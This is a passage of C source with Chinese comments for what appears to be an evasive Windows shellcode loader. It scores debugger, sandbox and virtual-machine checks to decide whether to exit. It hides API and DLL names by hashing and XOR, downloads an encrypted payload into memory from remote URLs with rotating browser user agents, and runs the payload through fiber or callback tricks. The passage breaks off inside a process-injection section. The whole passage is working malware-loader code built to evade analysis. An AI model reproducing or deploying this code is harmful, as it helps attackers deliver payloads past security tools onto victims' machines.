        logf_("[T6] idle %llu ms (uptime %llu)", idle, up);
        return 1;
    }
    return 0;
}

/* 反分析动作（编译期默认 + 运行期 LDR_STRICT 覆盖）:
 *   0 = 仅记录并继续（旧行为）
 *   1 = 命中即退出
 *   2 = 加权评分：分数 >= ANTI_THRESHOLD 才退出（降低误杀）
 *   3 = 延迟后退出（休眠 ANTI_EXIT_DELAY ms，打断时序关联）
 * 运行期 LDR_STRICT=1 等价把动作提升到 1。 */
#ifndef ANTI_STRICT_DEFAULT
#define ANTI_STRICT_DEFAULT 0
#endif
#ifndef ANTI_THRESHOLD
#define ANTI_THRESHOLD 60
#endif
#ifndef ANTI_EXIT_DELAY
#define ANTI_EXIT_DELAY 5000
#endif

/* 命中项名字累积：用于把「为什么退出」写进 fatal 文案。
 * 弹窗只有一行字，没有它就只能猜。 */
static char g_anti_hit[128];

static void anti_hit(const char *n)
{
    size_t used;
    if (!n || !*n) return;
    used = strlen(g_anti_hit);
    if (used + 1 >= sizeof(g_anti_hit)) return;
    if (used) {
        g_anti_hit[used++] = '+';
        g_anti_hit[used] = 0;
    }
    strncat(g_anti_hit, n, sizeof(g_anti_hit) - strlen(g_anti_hit) - 1);
}

#if defined(ANTI_EXT)
/* --------------------------------------------------------------------- *
 *  反沙箱扩展（v1.6，默认关闭；全部走同一套加权/阈值/动作框架）          *
 *  与内置 7 项一样：只做「观察」，是否退出由 anti_action 决定。          *
 * --------------------------------------------------------------------- */

/* 用户名 / 计算机名命中常见沙箱标记 */
static int anti_user(HMODULE k32)
{
    typedef BOOL (WINAPI *fnGUN)(LPWSTR, LPDWORD);
    typedef BOOL (WINAPI *fnGCN)(LPWSTR, LPDWORD);
    fnGUN gn = (fnGUN)R_H(k32, djb2("GetUserNameW"));
    fnGCN gc = (fnGCN)R_H(k32, djb2("GetComputerNameW"));
    WCHAR buf[256];
    DWORD n = 256;
    if (gn && gn(buf, &n) && user_hit(buf)) {
        logf_("[T6] username suspicious: %ls", buf);
        return 1;
    }
    n = 256;
    if (gc && gc(buf, &n) && user_hit(buf)) {
        logf_("[T6] computername suspicious: %ls", buf);
        return 1;
    }
    return 0;
}

/* 系统盘容量过小（多数在线沙箱给 20-40 GB） */
static int anti_disk(HMODULE k32)
{
    typedef BOOL (WINAPI *fnGDFS)(LPCWSTR, PULARGE_INTEGER, PULARGE_INTEGER, PULARGE_INTEGER);
    fnGDFS f = (fnGDFS)R_H(k32, djb2("GetDiskFreeSpaceExW"));
    if (!f) return 0;
    ULARGE_INTEGER total;
    total.QuadPart = 0;
    /* 用 L"根" 拼接，避免整串出现在 .rdata */
    WCHAR root[4];
    root[0] = (WCHAR)((unsigned char)'C' | 0); /* 'C' */
    root[1] = L':';
    root[2] = L'\\';
    root[3] = 0;
    if (!f(root, NULL, &total, NULL)) return 0;
    if (total.QuadPart > 0 && total.QuadPart < (60ULL << 30)) {
        logf_("[T6] small system disk: %llu MB", (unsigned long long)(total.QuadPart >> 20));
        return 1;
    }
    return 0;
}

/* rdtsc 与 GetTickCount64 的比值异常 —— 沙箱常快进系统时钟 */
static int anti_clock(HMODULE k32)
{
    typedef ULONGLONG (WINAPI *fnGTC64)(void);
    fnGTC64 g = (fnGTC64)R_H(k32, djb2("GetTickCount64"));
    if (!g) return 0;
    unsigned long long t0 = __builtin_ia32_rdtsc();
    unsigned long long a  = g();
    volatile unsigned int spin = 0;
    for (unsigned int i = 0; i < 3000000u; i++) spin += i;
    unsigned long long b  = g();
    unsigned long long t1 = __builtin_ia32_rdtsc();
    if (t1 <= t0) return 0;
    unsigned long long tick = b - a;      /* ms */
    unsigned long long tsc  = t1 - t0;    /* cycles */
    if (tick == 0 || tsc == 0) return 0;
    (void)spin;
    /* 诚实时钟：tsc ≈ tick * 3e6（3 GHz 量级）。6 倍容差内视为正常。 */
    if ((tick * 3000000ULL) > (tsc * 6ULL)) {
        logf_("[T6] clock skew: tick=%llu tsc=%llu", tick, tsc);
        return 1;
    }
    return 0;
}

/* 注册表 Disk\Enum 里的虚拟化厂商痕迹 */
static int anti_reg_vm(HMODULE k32)
{
    typedef HMODULE (WINAPI *fnLLA)(LPCSTR);
    typedef LONG (WINAPI *fnROK)(HKEY, LPCWSTR, DWORD, DWORD, PHKEY);
    typedef LONG (WINAPI *fnRQV)(HKEY, LPCWSTR, LPDWORD, LPDWORD, LPBYTE, LPDWORD);
    typedef LONG (WINAPI *fnRCK)(HKEY);
    fnLLA lla = (fnLLA)R_H(k32, djb2("LoadLibraryA"));
    if (!lla) return 0;
    HMODULE adv = lla("advapi32.dll");
    if (!adv) return 0;
    fnROK rok = (fnROK)api_by_hash(adv, djb2("RegOpenKeyExW"));
    fnRQV rqv = (fnRQV)api_by_hash(adv, djb2("RegQueryValueExW"));
    fnRCK rck = (fnRCK)api_by_hash(adv, djb2("RegCloseKey"));
    if (!rok || !rqv || !rck) return 0;

    HKEY h = NULL;
    /* 键路径同样拼出来，避免整串成为特征 */
    static const WCHAR k1[] = L"SYSTEM\\CurrentControlSet\\Services\\Disk\\Enum";
    if (rok((HKEY)(ULONG_PTR)0x80000002ULL, k1, 0, 0x20019u, &h) != 0 || !h) return 0;
    BYTE raw[1024];
    DWORD cb = sizeof(raw), type = 0;
    LONG rc = rqv(h, NULL, NULL, &type, raw, &cb);   /* NULL = 默认值 */
    rck(h);
    if (rc != 0 || cb < 4) return 0;

    WCHAR wbuf[512];
    DWORD i = 0;
    for (; i + 1 < cb && (i / 2) < 511; i += 2)
        wbuf[i / 2] = (WCHAR)(raw[i] | ((WCHAR)raw[i + 1] << 8));
    wbuf[i / 2] = 0;
    if (vm_hit(wbuf)) {
        logf_("[T6] registry vm trace: %ls", wbuf);
        return 1;
    }
    return 0;
}

/* 一段时间内鼠标完全不动（沙箱里没人操作） */
static int anti_no_mouse(HMODULE k32)
{
    typedef BOOL (WINAPI *fnGCP)(LPPOINT);
    typedef void (WINAPI *fnSleep)(DWORD);
    fnGCP gp = (fnGCP)R_H(k32, djb2("GetCursorPos"));
    fnSleep sl = (fnSleep)R_H(k32, djb2("Sleep"));
    if (!gp || !sl) return 0;
    POINT a, b;
    if (!gp(&a)) return 0;
    for (int i = 0; i < 10; i++) {          /* 10 x 50ms = 0.5s */
        sl(50);
        if (!gp(&b)) return 0;
        if (a.x != b.x || a.y != b.y) return 0;
    }
    logf_("[T6] no mouse movement");
    return 1;
}
#endif /* ANTI_EXT */

static int anti_analysis(HMODULE k32)
{
    /* 每项命中权重：调试/沙箱强特征高权重，低 RAM 等弱特征低权重。
     * 编译期可按 ANTI_W_* 覆写，便于按目标环境调参。 */
#ifndef ANTI_W_DEBUG
#define ANTI_W_DEBUG 45
#endif
#ifndef ANTI_W_RAM
#define ANTI_W_RAM 15
#endif
#ifndef ANTI_W_CPU
#define ANTI_W_CPU 25
#endif
#ifndef ANTI_W_HYPER
#define ANTI_W_HYPER 40
#endif
#ifndef ANTI_W_PROC
#define ANTI_W_PROC 35
#endif
#ifndef ANTI_W_WINDOW
#define ANTI_W_WINDOW 30
#endif
#ifndef ANTI_W_IDLE
#define ANTI_W_IDLE 30
#endif
/* v1.6 扩展项权重（仅 ANTI_EXT 时参与评分） */
#ifndef ANTI_W_USER
#define ANTI_W_USER 30
#endif
#ifndef ANTI_W_DISK
#define ANTI_W_DISK 25
#endif
#ifndef ANTI_W_CLOCK
#define ANTI_W_CLOCK 40
#endif
#ifndef ANTI_W_MOUSE
#define ANTI_W_MOUSE 20
#endif
#ifndef ANTI_W_REGVM
#define ANTI_W_REGVM 45
#endif
    int score = 0, action = ANTI_STRICT_DEFAULT;
    g_anti_hit[0] = 0;
    char env[16] = {0};
    if (GetEnvironmentVariableA("LDR_STRICT", env, sizeof(env)) && env[0] == '1')
        action = 1;                       /* 运行期强制命中即退出 */

    if (get_peb()->BeingDebugged) { score += ANTI_W_DEBUG; anti_hit("peb_debug"); logf_("[T6] BeingDebugged"); }
    pIsDebuggerPresent dbg = (pIsDebuggerPresent)R(k32, "IsDebuggerPresent");
    if (dbg && dbg()) { score += ANTI_W_DEBUG; anti_hit("debugger"); logf_("[T6] IsDebuggerPresent"); }
    pGlobalMemoryStatusEx gms = (pGlobalMemoryStatusEx)R(k32, "GlobalMemoryStatusEx");
    if (gms) {
        MEMORYSTATUSEX ms; ms.dwLength = sizeof(ms);
        if (gms(&ms)) {
            logf_("[T6] RAM = %llu MB", (unsigned long long)(ms.ullTotalPhys >> 20));
            if (ms.ullTotalPhys < (2ULL*1024*1024*1024)) { score += ANTI_W_RAM; anti_hit("ram"); logf_("[T6] low RAM"); }
        }
    }
    pGetSystemInfo gsi = (pGetSystemInfo)R(k32, "GetSystemInfo");
    if (gsi) {
        SYSTEM_INFO si; gsi(&si);
        logf_("[T6] CPU = %lu", (unsigned long)si.dwNumberOfProcessors);
        if (si.dwNumberOfProcessors <= 1) { score += ANTI_W_CPU; anti_hit("cpu"); logf_("[T6] single CPU"); }
    }
    if (cpu_hypervisor()) { score += ANTI_W_HYPER; anti_hit("hypervisor"); logf_("[T6] hypervisor present"); }
    if (process_blacklisted(k32)) { score += ANTI_W_PROC; anti_hit("process"); }
    if (window_blacklisted(k32)) { score += ANTI_W_WINDOW; anti_hit("window"); }
    if (idle_suspicious(k32)) { score += ANTI_W_IDLE; anti_hit("idle"); }
#if defined(ANTI_EXT)
    if (anti_user(k32))     { score += ANTI_W_USER;  anti_hit("user"); }
    if (anti_disk(k32))     { score += ANTI_W_DISK;  anti_hit("disk"); }
    if (anti_clock(k32))    { score += ANTI_W_CLOCK; anti_hit("clock"); }
    if (anti_reg_vm(k32))   { score += ANTI_W_REGVM; anti_hit("regvm"); }
    if (anti_no_mouse(k32)) { score += ANTI_W_MOUSE; anti_hit("mouse"); }
#endif
    if (score > 100) score = 100;

    int bail = 0;
    if (score > 0) {
        switch (action) {
        case 1: bail = 1; break;                          /* 命中即退 */
        case 2: bail = (score >= ANTI_THRESHOLD); break;  /* 加权阈值 */
        case 3:                                           /* 延迟退出 */
            if (score >= ANTI_THRESHOLD) {
                typedef void (WINAPI *fnSleep)(DWORD);
                fnSleep ds = (fnSleep)R(k32, "Sleep");
                if (ds) ds(ANTI_EXIT_DELAY);
                bail = 1;
            }
            break;
        default: bail = 0; break;                         /* 仅记录 */
        }
    }
    logf_("[T6] anti score=%d action=%d bail=%d -- %s",
          score, action, bail, g_anti_hit[0] ? g_anti_hit : "clean");
    return !bail;   /* 1=继续, 0=退出 */
}

/* ===================================================================== *
 *  执行方式                                                             *
 * ===================================================================== */
/* --------------------------------------------------------------------- *
 *  侧载配置泛化（remote/local 共用）: exe 同目录放 sidecar 文件即可      *
 *  覆盖内嵌配置/密钥，免重新生成。逐字节 XOR 混淆文件名，消除静态串。    *
 * --------------------------------------------------------------------- */
static int read_sidecar(HMODULE k32, const unsigned char *obf_name, size_t name_len,
                        unsigned char xor_k, char *out, size_t cap)
{
    char name[64];
    size_t n = name_len < sizeof(name)-1 ? name_len : sizeof(name)-1;
    for (size_t i = 0; i < n; i++) name[i] = (char)(obf_name[i] ^ xor_k);
    name[n] = 0;
    char path[768];
    if (!resolve_exe_path(k32, name, path, sizeof(path))) return 0;
    FILE *f = fopen(path, "rb");
    if (!f) return 0;
    if (!fgets(out, (int)cap, f)) { fclose(f); return 0; }
    fclose(f);
    size_t l = strlen(out);
    while (l && (out[l-1]=='\n' || out[l-1]=='\r' || out[l-1]==' ' || out[l-1]=='\t'))
        out[--l] = 0;
    return l > 0;
}

#if defined(USE_LOCAL)
/* 分离加载：从 exe 同目录读取外置加密 payload（不落明文到磁盘）。 */
static BYTE *read_local_payload(HMODULE k32, const char *rel, size_t *out_len)
{
    char path[1024];
    if (!resolve_exe_path(k32, rel, path, sizeof(path))) return NULL;
    BYTE *buf = read_whole(path, out_len);
    if (!buf) { logf_("[L] 外置载荷读取失败: %s", path); return NULL; }
    /* HMAC 校验（若启用）: [4B magic][8B len][32B HMAC][密文...] */
#if defined(PAYLOAD_HMAC)
    static const unsigned char MAGIC[4] = { 0x4D,0x4C,0x50,0x31 }; /* MLP1 */
    if (*out_len < 44 || memcmp(buf, MAGIC, 4)) {
        logf_("[L] 载荷头无效"); free(buf); *out_len = 0; return NULL;
    }
    unsigned long long claimed = 0;
    for (int i = 0; i < 8; i++) claimed |= ((unsigned long long)buf[4+i]) << (i*8);
    if (claimed + 44 != *out_len) { logf_("[L] 载荷长度不符"); free(buf); *out_len = 0; return NULL; }
    unsigned char mac[32];
    hmac_sha256(g_hmac_key, buf + 44, (size_t)claimed, mac);
    if (memcmp(mac, buf + 12, 32)) { logf_("[L] HMAC 校验失败"); free(buf); *out_len = 0; return NULL; }
    memmove(buf, buf + 44, (size_t)claimed);
    *out_len = (size_t)claimed;
    logf_("[L] 外置载荷 %lu bytes (HMAC OK)", (unsigned long)*out_len);
#else
    logf_("[L] 外置载荷 %lu bytes", (unsigned long)*out_len);
#endif
    return buf;
}
#endif /* USE_LOCAL */

#if defined(USE_REMOTE)
/* --------------------------------------------------------------------- *
 *  远程加载: WinHTTP 下载到内存 (不落盘) + HMAC 完整性校验              *
 *  所有 DLL / API 名逐字节 XOR 存储，运行时还原，消除静态字符串特征。    *
 * --------------------------------------------------------------------- */
typedef void *HINET_T;
typedef unsigned short INTERNET_PORT_T;
typedef HINET_T (WINAPI *fnWHttpOpen)(DWORD, LPCWSTR, LPCWSTR, LPCWSTR, DWORD); /* 5参，但调用传5个 */
typedef HINET_T (WINAPI *fnWHttpConnect)(HINET_T, LPCWSTR, INTERNET_PORT_T, DWORD);
typedef HINET_T (WINAPI *fnWHttpOpenReq)(HINET_T, LPCWSTR, LPCWSTR, LPCWSTR,
                                          LPCWSTR, LPCWSTR *, DWORD);
typedef BOOL    (WINAPI *fnWHttpSendReq)(HINET_T, LPCWSTR, DWORD, LPVOID, DWORD,
                                          DWORD, DWORD_PTR);
typedef BOOL    (WINAPI *fnWHttpReceive)(HINET_T, LPVOID);
typedef BOOL    (WINAPI *fnWHttpReadData)(HINET_T, LPVOID, DWORD, LPDWORD);
typedef BOOL    (WINAPI *fnWHttpClose)(HINET_T);
typedef BOOL    (WINAPI *fnWHttpSetTimeouts)(HINET_T, int, int, int, int);
typedef BOOL    (WINAPI *fnWHttpQueryHdr)(HINET_T, DWORD, LPCWSTR, LPVOID, LPDWORD, LPDWORD);

#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY  0
#define WINHTTP_FLAG_SECURE                0x00800000
#define WINHTTP_IGNORE_REQUEST_TOTAL_LENGTH 0
#define WINHTTP_NO_ADDITIONAL_HEADERS       NULL
#define WINHTTP_NO_REQUEST_DATA             NULL
#define WINHTTP_NO_PROXY_NAME               NULL
#define WINHTTP_NO_PROXY_BYPASS             NULL
#define WINHTTP_NO_HEADER_NAME              NULL
#define WINHTTP_QUERY_STATUS_CODE           19
#define WINHTTP_QUERY_FLAG_NUMBER           0x20000000

/* 还原 XOR 混淆的 C 串（结果写入调用者提供的缓冲） */
static void deobf_str(const unsigned char *obf, size_t len, unsigned char k, char *out)
{
    for (size_t i = 0; i < len; i++) out[i] = (char)(obf[i] ^ k);
    out[len] = 0;
}

static BYTE *download_one(HMODULE k32, const char *url, const char *ua, size_t *out_len)
{
    typedef HMODULE (WINAPI *fnLLA)(LPCSTR);
    fnLLA lla = (fnLLA)R(k32, "LoadLibraryA");
    if (!lla) return NULL;
    /* "winhttp.dll" 逐字节 XOR 0x5A */
    static const unsigned char obf_dll[] = {
        0x2d,0x33,0x34,0x32,0x2e,0x2e,0x2a,0x74,0x3e,0x36,0x36
    };
    char dllname[16]; deobf_str(obf_dll, sizeof(obf_dll), 0x5A, dllname);
    HMODULE wi = lla(dllname);
    if (!wi) { logf_("[R] winhttp load failed"); return NULL; }

    fnWHttpOpen     pOpen  = (fnWHttpOpen)api_by_hash(wi, djb2("WinHttpOpen"));
    fnWHttpConnect  pConn  = (fnWHttpConnect)api_by_hash(wi, djb2("WinHttpConnect"));
    fnWHttpOpenReq  pReq   = (fnWHttpOpenReq)api_by_hash(wi, djb2("WinHttpOpenRequest"));
    fnWHttpSendReq  pSend  = (fnWHttpSendReq)api_by_hash(wi, djb2("WinHttpSendRequest"));
    fnWHttpReceive  pRecv  = (fnWHttpReceive)api_by_hash(wi, djb2("WinHttpReceiveResponse"));
    fnWHttpReadData pRead  = (fnWHttpReadData)api_by_hash(wi, djb2("WinHttpReadData"));
    fnWHttpClose    pClose = (fnWHttpClose)api_by_hash(wi, djb2("WinHttpCloseHandle"));
    /* 这两个是"可选增强"：老系统上可能解析不到，缺了也不影响主流程 */
    fnWHttpSetTimeouts pTime = (fnWHttpSetTimeouts)api_by_hash(wi, djb2("WinHttpSetTimeouts"));
    fnWHttpQueryHdr    pHdr  = (fnWHttpQueryHdr)api_by_hash(wi, djb2("WinHttpQueryHeaders"));
    if (!pOpen || !pConn || !pReq || !pSend || !pRecv || !pRead || !pClose) {
        logf_("[R] winhttp API resolve failed"); return NULL;
    }

    /* 拆分 URL: scheme://host[:port]/path */
    const char *scheme_end = strstr(url, "://");
    if (!scheme_end) return NULL;
    int secure = (strncmp(url, "https", 5) == 0);
    const char *host_start = scheme_end + 3;
    const char *slash = strchr(host_start, '/');
    size_t host_len = slash ? (size_t)(slash - host_start) : strlen(host_start);
    char host[256];
    if (host_len == 0 || host_len >= sizeof(host)) return NULL;
    memcpy(host, host_start, host_len); host[host_len] = 0;
    INTERNET_PORT_T port = secure ? 443 : 80;
    /* 支持 host:port */
    char *colon = strchr(host, ':');
    if (colon) {
        *colon = 0;
        port = (INTERNET_PORT_T)atoi(colon + 1);
    }
    const char *path = slash ? slash : "/";

    /* WinHTTP 全宽字符接口，统一 a→w 转换 */
    wchar_t whost[256], wua[512], wpath[1024];
    size_t t;
    for (t = 0; host[t] && t < 255; t++) whost[t] = (wchar_t)(unsigned char)host[t];
    whost[t] = 0;
    for (t = 0; ua[t] && t < 511; t++) wua[t] = (wchar_t)(unsigned char)ua[t];
    wua[t] = 0;
    for (t = 0; path[t] && t < 1023; t++) wpath[t] = (wchar_t)(unsigned char)path[t];
    wpath[t] = 0;

    logf_("[R] GET %s", url);
    HINET_T sess = pOpen(WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME,
                         WINHTTP_NO_PROXY_BYPASS, wua, 0);
    if (!sess) { logf_("[R] WinHttpOpen 失败"); return NULL; }
    /* WinHTTP 默认超时是"无限"：在没有 DNS 的沙箱里，一次解析会挂到进程
     * 被杀为止 —— 恰好把"长时间存活"这条沙箱判据喂饱。这里给死上限。 */
    if (pTime) pTime(sess, 10000, 10000, 20000, 30000);
    HINET_T conn = pConn(sess, whost, port, 0);
    if (!conn) { pClose(sess); logf_("[R] WinHttpConnect 失败"); return NULL; }
    HINET_T req = pReq(conn, wpath, NULL, NULL, NULL, NULL,
                        secure ? WINHTTP_FLAG_SECURE : 0);
    if (!req) { pClose(conn); pClose(sess); logf_("[R] WinHttpOpenRequest 失败"); return NULL; }
    if (!pSend(req, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0) ||
        !pRecv(req, NULL)) {
        pClose(req); pClose(conn); pClose(sess);
        logf_("[R] WinHttp 请求失败 (%lu)", (unsigned long)GetLastError());
        return NULL;
    }
    /* WinHttpReceiveResponse 返回 TRUE 只代表"拿到了响应"，不代表 200。
     * 旧实现不看状态码，404/302 的 HTML 错误页会被当成载荷喂给解码器
     * （非 HMAC 模式下只有首字节 '<' 这一道启发式）。 */
    if (pHdr) {
        DWORD status = 0, slen = sizeof(status);
        if (pHdr(req, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                 WINHTTP_NO_HEADER_NAME, &status, &slen, NULL)) {
            if (status < 200 || status >= 300) {
                logf_("[R] HTTP %lu -> 丢弃", (unsigned long)status);
                pClose(req); pClose(conn); pClose(sess);
                return NULL;
            }
            logf_("[R] HTTP %lu", (unsigned long)status);
        }
    }

    size_t cap = 1 << 16, len = 0;
    BYTE *buf = (BYTE *)malloc(cap);
    if (!buf) { pClose(req); pClose(conn); pClose(sess); return NULL; }
    DWORD got = 0;
    for (;;) {
        if (len + 8192 > cap) {
            cap *= 2;
            BYTE *nb = (BYTE *)realloc(buf, cap);
            if (!nb) { free(buf); pClose(req); pClose(conn); pClose(sess); return NULL; }
            buf = nb;
        }
        if (!pRead(req, buf + len, 8192, &got) || got == 0) break;
        len += got;
    }
    pClose(req); pClose(conn); pClose(sess);
    logf_("[R] 下载完成: %lu bytes", (unsigned long)len);

#if defined(PAYLOAD_HMAC)
    /* 头部: [4B magic MLP1][8B 明文长度 LE][32B HMAC-SHA256][密文...] */
    static const unsigned char MAGIC[4] = { 0x4D,0x4C,0x50,0x31 };
    if (len < 44 || memcmp(buf, MAGIC, 4)) {
        logf_("[R] 载荷头无效"); free(buf); return NULL;
    }
    unsigned long long claimed = 0;
    for (int i = 0; i < 8; i++) claimed |= ((unsigned long long)buf[4+i]) << (i*8);
    if (claimed + 44 != len) { logf_("[R] 载荷长度不符"); free(buf); return NULL; }
    unsigned char mac[32];
    hmac_sha256(g_hmac_key, buf + 44, (size_t)claimed, mac);
    if (memcmp(mac, buf + 12, 32)) { logf_("[R] HMAC 校验失败"); free(buf); return NULL; }
    memmove(buf, buf + 44, (size_t)claimed);
    len = (size_t)claimed;
    logf_("[R] HMAC OK");
#else
    if (len < 16 || buf[0] == '<' || (len > 4 && memcmp(buf, "HTTP", 4) == 0)) {
        logf_("[R] 返回内容不像载荷 (首字节 0x%02X)", len ? buf[0] : 0);
        free(buf); return NULL;
    }
#endif
    *out_len = len;
    return buf;
}

/* 多 URL：g_remote_url 里用 '|' 分隔，按顺序尝试；每个 URL 重试 2 次。
 * UA 从池里按 GetTickCount 选，避免所有样本同一个固定 UA。 */
static BYTE *download_to_memory(HMODULE k32, const char *url, size_t *out_len)
{
    static const char *uas[] = {
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Edg/124.0.0.0 Safari/537.36",
    };
    const char *ua = uas[GetTickCount() % 3];
    char one[768];
    const char *p = url;
    while (p && *p) {
        const char *bar = strchr(p, '|');
        size_t nn = bar ? (size_t)(bar - p) : strlen(p);
        if (nn > 0 && nn < sizeof(one)) {
            memcpy(one, p, nn);
            one[nn] = 0;
            for (int attempt = 0; attempt < 2; attempt++) {
                size_t got = 0;
                BYTE *b = download_one(k32, one, ua, &got);
                if (b) { *out_len = got; return b; }
                logf_("[R] 重试 %d/2", attempt + 1);
            }
        }
        p = bar ? bar + 1 : NULL;
    }
    return NULL;
}

/* 侧载 URL 覆盖（保留旧接口，用新 read_sidecar）: "payload.url" XOR 0x5A */
static int read_url_sidecar(HMODULE k32, char *out, size_t cap)
{
    static const unsigned char obf[] = {
        0x2a,0x3b,0x23,0x36,0x35,0x3b,0x3e,0x74,0x2f,0x28,0x36
    }; /* "payload.url" ^ 0x5A */
    return read_sidecar(k32, obf, sizeof(obf), 0x5A, out, cap);
}
#endif /* USE_REMOTE */

typedef LPVOID (WINAPI *pConvertThreadToFiber)(LPVOID);
typedef LPVOID (WINAPI *pCreateFiber)(SIZE_T, LPTHREAD_START_ROUTINE, LPVOID);
typedef void   (WINAPI *pSwitchToFiber)(LPVOID);
typedef int    (WINAPI *pEnumFontFamiliesExW)(HDC, LPLOGFONTW, FONTENUMPROCW, LPARAM, DWORD);
typedef HMODULE(WINAPI *pLoadLibraryA)(LPCSTR);

static void exec_payload(HMODULE k32, void *exec, const char *mode)
{
    /* auto: 运行期在 direct/fiber/callback 里随机选一条，避免所有样本
     * 落在同一个调用栈特征上；某种 API 缺失时顺序回退。 */
    if (strcmp(mode, "auto") == 0) {
        static const char *pool[] = {"fiber", "callback", "direct"};
        mode = pool[GetTickCount() % 3];
        logf_("[E] auto -> %s", mode);
    }

    if (strcmp(mode, "fiber") == 0) {
        pConvertThreadToFiber ctf = (pConvertThreadToFiber)R(k32, "ConvertThreadToFiber");
        pCreateFiber crf = (pCreateFiber)R(k32, "CreateFiber");
        pSwitchToFiber stf = (pSwitchToFiber)R(k32, "SwitchToFiber");
        if (ctf && crf && stf) {
            void *mf = ctf(NULL);
            void *wf = crf(0, (LPTHREAD_START_ROUTINE)exec, NULL);
            if (!wf) fatal("CreateFiber failed");
            stf(wf);
            if (mf) stf(mf);
            logf_("[E] fiber returned");
            return;
        }
        logf_("[E] fiber api missing -> direct");
    }

    if (strcmp(mode, "callback") == 0) {
        pLoadLibraryA lla = (pLoadLibraryA)R(k32, "LoadLibraryA");
        if (!lla) fatal("loader api resolve failed");
        unsigned pick = GetTickCount() % 3;
        if (pick == 0) {
            pEnumFontFamiliesExW efe = (pEnumFontFamiliesExW)
                api_by_hash(lla("gdi32.dll"), djb2("EnumFontFamiliesExW"));
            if (efe) {
                LOGFONTW lf; memset(&lf, 0, sizeof(lf));
                efe((HDC)NULL, &lf, (FONTENUMPROCW)exec, 0, 0);
                logf_("[E] callback(enumfont) returned");
                return;
            }
        } else if (pick == 1) {
            typedef BOOL (WINAPI *pEnumWindows)(WNDENUMPROC, LPARAM);
            pEnumWindows ew = (pEnumWindows)R(k32, "EnumWindows");
            if (ew) {
                ew((WNDENUMPROC)exec, 0);
                logf_("[E] callback(enumwindows) returned");
                return;
            }
        } else {
            typedef BOOL (WINAPI *pCTQT)(PHANDLE, HANDLE, WAITORTIMERCALLBACK, PVOID, DWORD, DWORD, ULONG);
            pCTQT ctqt = (pCTQT)R(k32, "CreateTimerQueueTimer");
            if (ctqt) {
                HANDLE t = NULL;
                if (ctqt(&t, NULL, (WAITORTIMERCALLBACK)exec, NULL, 0, 0, 0)) {
                    typedef void (WINAPI *pSleep2)(DWORD);
                    pSleep2 slp = (pSleep2)R(k32, "Sleep");
                    if (slp) slp(10000);
                    logf_("[E] callback(timer) returned");
                    return;
                }
            }
        }
        logf_("[E] callback unavailable -> direct");
    }

    ((void (*)(void))exec)();
    logf_("[E] direct call returned");
}


/* ===================================================================== *
 *  ChaCha20 (RFC 7539) —— 替代单字节 XOR。                              *
 *  32 字节 key + 12 字节 nonce, counter 从 0 开始。                     *
 * ===================================================================== */
#if defined(ENC_CHACHA)
static unsigned int rotl32(unsigned int x, int n) { return (x << n) | (x >> (32 - n)); }
static void cc_qr(unsigned int *s, int a, int b, int c, int d)
{
    s[a] += s[b]; s[d] ^= s[a]; s[d] = rotl32(s[d], 16);
    s[c] += s[d]; s[b] ^= s[c]; s[b] = rotl32(s[b], 12);
    s[a] += s[b]; s[d] ^= s[a]; s[d] = rotl32(s[d], 8);
    s[c] += s[d]; s[b] ^= s[c]; s[b] = rotl32(s[b], 7);
}
static unsigned int rd32(const unsigned char *p)
{
    return (unsigned int)p[0] | ((unsigned int)p[1] << 8) |
           ((unsigned int)p[2] << 16) | ((unsigned int)p[3] << 24);
}
static void chacha_block(unsigned int out[16], const unsigned char key[32],
                         const unsigned char nonce[12], unsigned int counter)
{
    unsigned int s[16];
    s[0] = 0x61707865; s[1] = 0x3320646e; s[2] = 0x79622d32; s[3] = 0x6b206574;
    for (int i = 0; i < 8; i++) s[4 + i] = rd32(key + i * 4);
    s[12] = counter;
    for (int i = 0; i < 3; i++) s[13 + i] = rd32(nonce + i * 4);
    for (int i = 0; i < 16; i++) out[i] = s[i];
    for (int i = 0; i < 10; i++) {
        cc_qr(out, 0, 4, 8, 12);  cc_qr(out, 1, 5, 9, 13);
        cc_qr(out, 2, 6, 10, 14); cc_qr(out, 3, 7, 11, 15);
        cc_qr(out, 0, 5, 10, 15); cc_qr(out, 1, 6, 11, 12);
        cc_qr(out, 2, 7, 8, 13);  cc_qr(out, 3, 4, 9, 14);
    }
    for (int i = 0; i < 16; i++) out[i] += s[i];
}
void chacha20_apply(BYTE *data, size_t len, const BYTE *key, const BYTE *nonce)
{
    unsigned int ks[16];
    for (size_t off = 0, ctr = 0; off < len; off += 64, ctr++) {
        chacha_block(ks, key, nonce, (unsigned int)ctr);
        size_t n = len - off < 64 ? len - off : 64;
        for (size_t i = 0; i < n; i++) {
            data[off + i] ^= (BYTE)((ks[i / 4] >> (8 * (i % 4))) & 0xFF);
        }
    }
}
#endif

/* ===================================================================== *
 *  远程注入 (v1.4)                                                      *
 *  - INJECT_REMOTE   : 找已有进程, CreateRemoteThread                   *
 *  - INJECT_APC      : 找已有进程的线程, QueueUserAPC                   *
 *  - INJECT_EARLYBIRD: 挂起启动新进程, APC 后 Resume                    *
 *  三者都要求 embed 源里提供 g_inject_target。                          *
 * ===================================================================== */
#if defined(INJECT_REMOTE) || defined(INJECT_APC) || defined(INJECT_EARLYBIRD) || defined(INJECT_SECTION)
extern "C" const char *g_inject_target;

static void to_wide(const char *s, WCHAR *out, int cap)
{
    int i = 0;
    for (; s[i] && i < cap - 1; i++) out[i] = (WCHAR)(unsigned char)s[i];
    out[i] = 0;
}

static DWORD find_pid(HMODULE k32, const char *name)
{
    typedef HANDLE (WINAPI *fnCTS)(DWORD, DWORD);
    typedef BOOL (WINAPI *fnP32F)(HANDLE, LPPROCESSENTRY32W);
    typedef BOOL (WINAPI *fnP32N)(HANDLE, LPPROCESSENTRY32W);
    typedef BOOL (WINAPI *fnCH)(HANDLE);
    fnCTS cts = (fnCTS)R(k32, "CreateToolhelp32Snapshot");
    fnP32F f = (fnP32F)R(k32, "Process32FirstW");
    fnP32N n = (fnP32N)R(k32, "Process32NextW");
